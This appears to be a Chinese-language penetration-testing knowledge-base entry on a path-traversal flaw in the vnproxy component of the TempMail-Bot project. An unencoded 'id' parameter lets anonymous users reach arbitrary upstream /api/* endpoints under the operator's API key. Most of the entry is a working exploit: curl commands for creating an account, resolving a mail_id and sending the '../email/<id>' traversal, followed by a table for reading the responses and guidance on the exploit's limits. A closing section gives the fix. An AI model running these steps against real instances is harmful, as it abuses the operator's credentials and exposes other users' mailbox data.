# TempMail-Bot vnproxy：`/api/vn/message?id=` 未编码拼接 → 借运营方 API key 打上游任意 /api/*

> 同主机无鉴权面的完整清单见知识库条目 `tempmail-bot-vnproxy-api-unauth-address-as-credential`（id=1697）。
> 本条只讲**参数注入/穿越**这一条独立原语，两者可组合：1697 负责「拿到合法地址与 mail_id」，本条负责「越过只读自己那封信的边界，用运营方身份访问上游任意端点」。

## 1. 原理

`vnproxy.py` 的 `handle_messages` 逻辑大致是：

```
id  = query.get('id')                 # 用户可控，未做 quote/校验
url = f"{UPSTREAM}/api/message/{id}"  # 直接字符串拼接
r   = requests.get(url, headers={"Authorization": f"Bearer {OPERATOR_KEY}"})
data = r.json().get('data')
msg  = message_view(data)             # 期望 dict；非 dict 直接 AttributeError
```

两个缺陷叠加：

1. **URL 拼接前不编码、不校验** → `id=../email/3287253` 把路径从 `/api/message/...` 上跳到 `/api/email/3287253`。
2. **请求头固定携带运营方 Bearer API key** → 上跳后的请求仍然是「合法商户身份」，上游照单全收。

结果：任何匿名访问者都能以运营方身份调用上游 `tempmail.id.vn` 的 `/api/*` 任意路径。

## 2. 前置条件

- 目标为 TempMail-Bot（SzeMeng76/TempMail-Bot）自建实例，`/api/vn/message` 存在（未列在 `domains`/`lv` 分支里也可直接打）。
- 无需 Cookie / Token / Authorization。
- 需要一个**本实例池内已存在的地址**——可匿名自建；以及它的上游 `mail_id`（`resolve` 返回）。
- 本机有系统代理时：`curl --noproxy '*'`。

## 3. 复现步骤

### 3.1 指纹 + 匿名建号

```bash
H=https://<HOST>
curl -sk --noproxy '*' "$H/api/vn/domains"
# 200 {"success":true,"data":["<vn域>",...]}

curl -sk --noproxy '*' -X POST "$H/api/vn/create" \
  -H 'Content-Type: application/json' \
  -d '{"prefix":"zz9q7x4k2m11680","domain":"<vn域>"}'
# 200 {"success":true,"data":{"address":"zz9q7x4k2m11680@<vn域>"}}
```

### 3.2 取上游 mail_id（正对照的基准）

```bash
curl -sk --noproxy '*' -X POST "$H/api/vn/resolve" \
  -H 'Content-Type: application/json' \
  -d '{"address":"zz9q7x4k2m11680@<vn域>"}'
# 200 {"success":true,"data":{"address":"...","mail_id":3287253}}
```

### 3.3 主判据：一级上跳

```bash
curl -sk --noproxy '*' -w '\n%{http_code}\n' \
  "$H/api/vn/message?address=zz9q7x4k2m11680@<vn域>&id=../email/3287253"
```

期望：

```
HTTP 200
{"success":true,"message":"ok","data":{"id":"None","from":"","sender_name":"",
 "subject":"","body":"","created_at":"","read_at":null}}
```

字段全空是**正常现象**：上游 `GET /api/email/3287253` 返回的是 `{"items":[]}`（邮箱对象里当前无邮件），`message_view` 把它当消息结构取了不存在的键。关键是服务端确实请求到了 `/api/email/3287253`——即穿越生效。

### 3.4 阴性对照（证明 502 ≠ 穿越失败）

```bash
curl -sk --noproxy '*' -w '\n%{http_code}\n' "$H/api/vn/message?address=<addr>&id=1"
# HTTP 502  "error code: 502"   (16 字节)
```

`id=1` 命中上游不存在的消息 → 返回非 dict → `message_view` 抛 `AttributeError` → 反向代理把 worker 崩成 502。所以「502」既可能是路径错，也可能是响应形态不对，必须用 `../email/<真实id>` 的 200 来区分。

## 4. 判据表

| 请求 | 回显 | 结论 |
|---|---|---|
| `id=<真实mail_id>` | 200，data 为该信内容 | 基线（正常读信） |
| `id=../email/<真实mail_id>` | 200，data 字段全空 | **穿越成立**（打到上游 /api/email/） |
| `id=1` | 502 `error code: 502` (16B) | handler 崩溃，非穿越结论 |
| `id=../email` | 502 (16B) | 列表端点已触达，但数组 data 崩 handler |
| `id=../domain` | 502 (16B) | 同上 |

## 5. 边界（别高估）

- **能**：以运营方 key 访问上游任意 `dict` 型响应的 `/api/*` 端点；按 id 逐条取邮箱对象/邮件对象。
- **不能**：直接批量导出账号级邮箱列表——`/api/email`、`/api/domain` 返回数组，`message_view` 必崩为 502。要扩到批量，需要换 handler（例如走 1697 条里 `/api/vn/messages` 的列表分支，或找另一个不重塑响应的代理端点）。
- **不要**用 `../../` 硬捅：一级 `../` 就落在 `/api/`，多写一层会跑到上游根目录变 404/502，反而误判。

## 6. 源码依据与修法

- 上游公开仓库 `SzeMeng76/TempMail-Bot` 的 `vnproxy.py`：`handle_messages` 内 `f"{base}/api/message/{id}"` 直接插值，无 `urllib.parse.quote`、无白名单、无 `..` 过滤；`requests` 调用固定带运营方 `Authorization: Bearer <KEY>`。
- 修法：`id` 先 `int()` 强转再拼；或改用 `urljoin(base, f"/api/message/{quote(str(id))}")` 并对最终 path 做前缀断言（必须仍以 `/api/message/` 开头）；同时给 handler 加 `isinstance(data, dict)` 保护，别把上游异常形态变成 502。